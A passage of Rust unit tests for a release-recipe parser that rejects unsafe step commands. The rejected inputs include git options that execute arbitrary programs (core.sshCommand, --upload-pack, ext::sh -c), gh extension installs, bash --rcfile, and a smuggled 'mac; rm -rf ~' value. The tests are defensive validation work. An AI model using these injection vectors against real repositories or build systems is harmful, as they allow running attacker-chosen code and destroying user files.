            "[\"arch\", \"-arm64\", \"bash\", \"scripts/release/testflight.sh\"]",
            "[\"xcrun\", \"altool\"]",
            "[\"python3.12\", \"-c\", \"1\"]",
            "[\"osascript\", \"-e\", \"1\"]",
            "[\"awk\", \"1\"]",
            "[\"find\", \".\", \"-exec\", \"x\", \"{}\"]",
            "[\"/tmp/x.sh\"]",
            "[\"/tmp/bash\", \"scripts/release/testflight.sh\"]",
            "[\"/Users/someone/bin/git\", \"push\"]",
            "[\"testflight.sh\"]",
            "[\"git-evil\"]",
            "[\"bash\", \"--rcfile\", \"x.sh\", \"scripts/release/testflight.sh\"]",
            "[\"git\"]",
            "[\"git\", \"-c\", \"core.sshCommand=x\", \"push\"]",
            "[\"git\", \"--exec-path=/tmp\", \"push\"]",
            "[\"git\", \"-C\", \"/tmp\", \"status\"]",
            "[\"git\", \"co\"]",
            "[\"git\", \"evil\"]",
            "[\"git\", \"submodule\", \"foreach\", \"x\"]",
            "[\"git\", \"config\", \"alias.x\", \"!x\"]",
            "[\"git\", \"fetch\", \"--upload-pack=x\", \"origin\"]",
            "[\"git\", \"push\", \"--receive-pack=x\", \"origin\"]",
            "[\"git\", \"push\", \"--exec=x\", \"origin\"]",
            "[\"git\", \"fetch\", \"--upload-pa=x\", \"origin\"]",
            "[\"git\", \"push\", \"--receive-p=x\", \"origin\"]",
            "[\"git\", \"push\", \"--exe=x\", \"origin\"]",
            "[\"git\", \"log\", \"--git=/tmp\"]",
            "[\"git\", \"push\", \"origin\", \"-c\"]",
            "[\"git\", \"ls-remote\", \"ext::sh -c x\"]",
            "[\"gh\"]",
            "[\"gh\", \"alias\", \"set\", \"x\", \"y\"]",
            "[\"gh\", \"extension\", \"install\", \"x/y\"]",
            "[\"gh\", \"--repo\", \"a/b\", \"run\", \"list\"]",
            "[\"gh\", \"somextension\"]",
        ] {
            let err = parse(&edit(publish, bad)).unwrap_err();
            assert!(err.contains("steps[1]"), "{bad}: {err}");
        }
        // A script run by an interpreter (with ./ in front, too), a script run by itself, git and an absolute interpreter are all fine.
        for good in ["[\"bash\", \"./scripts/release/testflight.sh\"]", "[\"./scripts/release/testflight.sh\"]", "[\"/bin/bash\", \"scripts/release/testflight.sh\"]", "[\"git\", \"push\", \"origin\", \"main\"]", "[\"git\", \"push\", \"--no-verify\", \"origin\", \"x\"]", "[\"git\", \"log\", \"--oneline\", \"--\", \"scripts\"]", "[\"gh\", \"run\", \"list\"]", "[\"node\", \"scripts/release/draft.mjs\", \"wait\"]", "[\"/usr/bin/git\", \"push\"]", "[\"./x.sh\"]"] {
            assert!(parse(&edit(publish, good)).is_ok(), "{good}");
        }
        // The phone's newest-build command and the install and rollback steps are held to the same rule.
        assert!(parse(&edit("[\"bash\", \"scripts/release/stage-mac.sh\", \"{version}\"]", "[\"npm\", \"run\", \"stage\"]")).is_err());
        assert!(parse(&edit("[\"bash\", \"scripts/release/stage-mac.sh\", \"{prev}\"]", "[\"bash\", \"-c\", \"x\"]")).is_err());
    }

    #[test]
    fn every_file_a_step_names_is_one_that_must_be_tracked_not_only_the_first() {
        let r = parse(&edit("[\"bash\", \"scripts/release/testflight.sh\"]", "[\"bash\", \"scripts/release/testflight.sh\", \"tools/extra.json\", \"./more.sh\", \"-x\", \"origin/main\"]")).unwrap();
        let files = script_files(&r);
        for f in ["scripts/release/testflight.sh", "tools/extra.json", "more.sh"] {
            assert!(files.contains(&f.to_string()), "{f}: {files:?}");
        }
        assert!(!files.iter().any(|f| f.contains("origin") || f == "-x"), "{files:?}");
        // git and gh are given names and refs, not files.
        let g = parse(&edit("[\"bash\", \"scripts/release/testflight.sh\"]", "[\"git\", \"tag\", \"notes.txt\"]")).unwrap();
        assert!(!script_files(&g).contains(&"notes.txt".to_string()));
    }

    #[test]
    fn a_run_has_the_steps_of_the_tracks_it_ships_in_the_recipes_order() {
        let r = parse(GOOD).unwrap();
        let ids = |w| plan(&r, w, &values()).unwrap().iter().map(|s| s.id.clone()).collect::<Vec<_>>();
        assert_eq!(ids(Which::Both), ["draft", "upload", "process"]);
        assert_eq!(ids(Which::Mac), ["draft"]);
        assert_eq!(ids(Which::Phone), ["upload", "process"]);
        // A TestFlight-only run needs no version at all.
        assert!(plan(&r, Which::Phone, &Values { build: Some(7), ..Default::default() }).is_ok());
    }

    #[test]
    fn a_window_or_a_phone_can_only_name_one_of_three_releases() {
        assert_eq!(Which::parse("both"), Some(Which::Both));
        assert_eq!(Which::parse("mac"), Some(Which::Mac));
        assert_eq!(Which::parse("phone"), Some(Which::Phone));
        for bad in ["", "BOTH", "all", "mac; rm -rf ~", "bash scripts/release/testflight.sh"] {
            assert_eq!(Which::parse(bad), None, "{bad:?}");
        }
    }

    #[test]
    fn the_hash_is_of_the_bytes_so_a_changed_recipe_is_another_one() {
        let a = hash_of(GOOD.as_bytes());
        assert_eq!(a.len(), 64);
        assert_ne!(a, hash_of(edit("\"timeout\": 3000", "\"timeout\": 3001").as_bytes()));
    }

    #[test]
    fn a_folder_with_no_recipe_has_none_and_a_broken_one_says_so() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(load(dir.path()), Ok(None));
        std::fs::create_dir_all(dir.path().join(".lantern")).unwrap();
        std::fs::write(dir.path().join(".lantern/ship.json"), "{not json").unwrap();
        assert!(load(dir.path()).unwrap_err().contains("not a valid recipe"));
        std::fs::write(dir.path().join(".lantern/ship.json"), GOOD).unwrap();
        let r = load(dir.path()).unwrap().unwrap();
        assert_eq!(r.hash, hash_of(GOOD.as_bytes()));
    }

    /// Lantern's own recipe is checked in, and holds only these programs: a change to it that runs something else shows up here.
    #[test]
    fn lanterns_own_recipe_is_valid_and_runs_only_what_a_release_needs() {
        let text = std::fs::read_to_string(std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../.lantern/ship.json")).expect("the repository's .lantern/ship.json");
        let r = parse(&text).expect("Lantern's own recipe is valid");
        let all: Vec<&Step> = r.steps.iter().chain(r.publish.iter()).chain(r.install.iter()).chain(r.rollback.iter().flat_map(|b| std::iter::once(&b.mark).chain(b.restore.iter()))).collect();
        assert!(all.len() >= 8);
        for s in all {
            let program = s.command[0].as_str();
            assert!(["bash", "node", "git"].contains(&program), "{}: {program}", s.id);
            if program == "bash" || program == "node" {
                assert!(s.command[1].starts_with("scripts/release/"), "{}: {:?}", s.id, s.command);
            }
        }
        assert!(plan(&r, Which::Both, &values()).is_ok());
        // A push never runs the repository's pre-push hook.
        assert!(all_commands(&r).filter(|c| c[0] == "git" && c.get(1).map(String::as_str) == Some("push")).all(|c| c.iter().any(|a| a == "--no-verify")));
    }
}
